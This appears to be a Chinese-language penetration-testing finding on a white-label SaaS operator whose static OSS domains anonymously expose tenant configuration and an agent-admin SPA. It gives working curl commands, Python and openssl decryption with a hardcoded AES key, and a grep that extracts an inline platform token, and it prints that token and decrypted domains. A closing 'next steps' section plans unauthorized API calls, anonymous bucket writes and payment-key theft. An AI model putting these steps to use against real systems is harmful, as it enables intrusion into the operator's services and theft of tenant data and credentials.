# 运营方静态托管域匿名暴露租户加密配置与代理后台 SPA（含跨租户桶绑定）

## 背景与原理
白标 SaaS 运营方会给每个租户的 OSS 桶加一个自建的美化域名，形如：

```
web-al-oss-<12位随机串>.<operator-root>   CNAME →  <bucket>-<siteCode>-ppp.oss-cn-hongkong.aliyuncs.com
                                         或    <bucket>-<siteCode>-ppp.s3.ap-east-1.amazonaws.com
```

该域名以 OSS 静态网站模式对外，未做任何访问控制。桶里除了首页产物，还躺着：

- `/cocos/config_data.json` —— 前端加密的全量运行配置（AES-128-ECB，key 硬编码在 bundle 里为 `thanks,pig4cloud`）
- `/agent/` —— 代理后台 SPA（index.html 内联平台级游客静态 token）

后果：仅凭「知道这个美化域名」就能离线还原某个租户的全部 `api_domain / lobby_domain / hotfix_domain / download`
域名、OSS/S3 桶地址、日志上报域、Telegram 机器人域；也能拿到代理后台前端与那枚全租户通用的静态 token。
主机名上的 siteCode 与配置里的 siteCode 不一致时（本例：运营方品牌域下的 web-al-oss-2g8f2t52x8 实际绑的是
`isepl9-2288-ppp`，配置 siteCode=2288，而非该品牌对应的 1366），就是**跨租户基础设施暴露**。

边界：桶级 `?list-type=2 / ?acl / ?policy / ?uploads` 全部 403，写入面不存在。
所以本条定性是 **「已知 Key 匿名读」**，不是「桶可匿名列举 / 可写」。

## 前置条件
- 已知或可枚举的美化域名（大厅首页静态资源 URL 首段、证书 SAN、被动 DNS、同 IP 反查同后缀主机）
- `python3` + `cryptography`（或 `pycryptodome`；也可靠 `openssl enc -d -aes-128-ecb -K <hex>`）
- 无任何凭据要求；有系统代理时全程 `--noproxy '*'`

## 复现步骤

### 1) 主机 → 桶 / 租户映射
```bash
nslookup web-al-oss-<id>.<operator-root>
# xxxbyh-1366-ppp.oss-cn-hongkong.aliyuncs.com   → 租户 1366
# isepl9-2288-ppp.oss-cn-hongkong.aliyuncs.com   → 租户 2288
```

### 2) 匿名取密文
```bash
curl -sk --noproxy '*' -D - \
  https://web-al-oss-<id>.<operator-root>/cocos/config_data.json -o c.json
# 判据：HTTP/1.1 200 OK / Content-Type: application/json / body 为纯 base64（3~6KB）
wc -c c.json
```

### 3) 离线解密
```python
import base64
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

key = b"thanks,pig4cloud"
ct  = base64.b64decode(open("c.json", "rb").read().strip())
pt  = Cipher(algorithms.AES(key), modes.ECB()).decryptor().update(ct)
print(pt[:-pt[-1]].decode())     # PKCS7 unpad

# 极简版本（openssl）：
# openssl enc -d -aes-128-ecb -K $(printf 'thanks,pig4cloud' | xxd -p) -in <(base64 -d c.json)
```

解出的字段结构（真实回显，已脱敏无关第三方）：
```json
{
  "siteCode": "2288",
  "api_domain":    ["https://8cc003.com", "https://8cc002.com", "..."],
  "lobby_domain":  ["https://8cc1xx.com", "... 共 15 个"],
  "hotfix_domain": ["https://8cc015.com", "..."],
  "web_bucket_url": [
    "https://isepl9-2288-ppp.oss-accelerate.aliyuncs.com/cocos/config_data.json",
    "https://op71jf-2288-ppp.s3.ap-east-1.amazonaws.com/cocos/config_data.json"
  ],
  "commonOssBucket": "https://sweykpro.pubs3static.com",
  "logReportUrl": ["..."],
  "tg_domain": {"botId": "7972461870", "tgDomain": "https://pisua.uuwtg.com"}
}
```

### 4) 匿名取代理后台 SPA 与内联静态 token
```bash
curl -sk --noproxy '*' \
  https://web-al-oss-<id>.<operator-root>/agent/index.html \
  | grep -oE 'data-is-agent-pc="?1|/assets/[A-Za-z0-9._/-]+\.js|token:"[0-9a-f-]{36}"'
```
判据：200 + `text/html` + ~100KB；含 `data-is-agent-pc="1"`、`/assets/theme-0/index.admin-agent.<hash>.js`、
内联 `token:"b2e3d672-9d88-47a7-81b4-9d7ffc62054f"`（两站同值 = 平台级游客静态 token，不是个人凭据）。

### 5) 跨租户错位判定
对比三处 siteCode：主机名/CNAME 桶名、`config_data.json` 解密出的 `siteCode`、该域名应有的品牌租户。
不一致即「运营方品牌域下挂了别人租户的桶」。

## 阴性对照 / 判据表
| 请求 | 期望 | 含义 |
|---|---|---|
| `GET /cocos/config_data.json` | 200 + `application/json` + base64 3~6KB | 匿名读成立 |
| `GET /agent/index.html` | 200 + ~100KB + `data-is-agent-pc=1` | 代理后台 SPA 匿名可读 |
| `GET /zzprobe-<随机>.txt` | 404 + ~310B | 键不存在，排除兜底页 |
| `GET <bucket>/?list-type=2&max-keys=5` | 403 `<Code>AccessDenied</Code>` | 不可列举 |
| `<bucket>/?acl`、`?policy`、`?uploads` | 403 `The bucket you access does not belong to you` | 桶级操作全封，无写面 |

## 价值兑现（下一步）
拿解出的 `api_domain[]` + 静态 token 直接打同族大厅：
- `/hall/api/gohal/bffApi` 未授权代发内部路由（token 可空）
- `/hall/api/finance/upload/presigned/urls`、`/hall/api/backstage/upload` 匿名写 OSS
- `/hall/api/**.json` 静态快照 → 支付 `sign_key` 泄露
- `tg_domain.botId` 可作为运营方基础设施指纹做资产测绘

## 失败常见原因
- **403 + AccessDenied**：该 host 未开站点级默认对象，或只映射特定 prefix；换 `/index.html`、`/agent/` 再试。
- **200 但返回 index.html**：静态网站兜底抢答，不是真命中；用随机键 404 对照确认。
- **解密乱码**：密文里有换行/BOM（先 `strip()`），或该租户换了 key（试 `sk.getSK/getRK` 等变体）。
- **token 调接口返回 410099**：静态 token 有版本失效，回到当前 SPA 重新抓。
- **走代理后 502/超时**：落到了不同边缘或静态域，一律 `--noproxy '*'` 直连。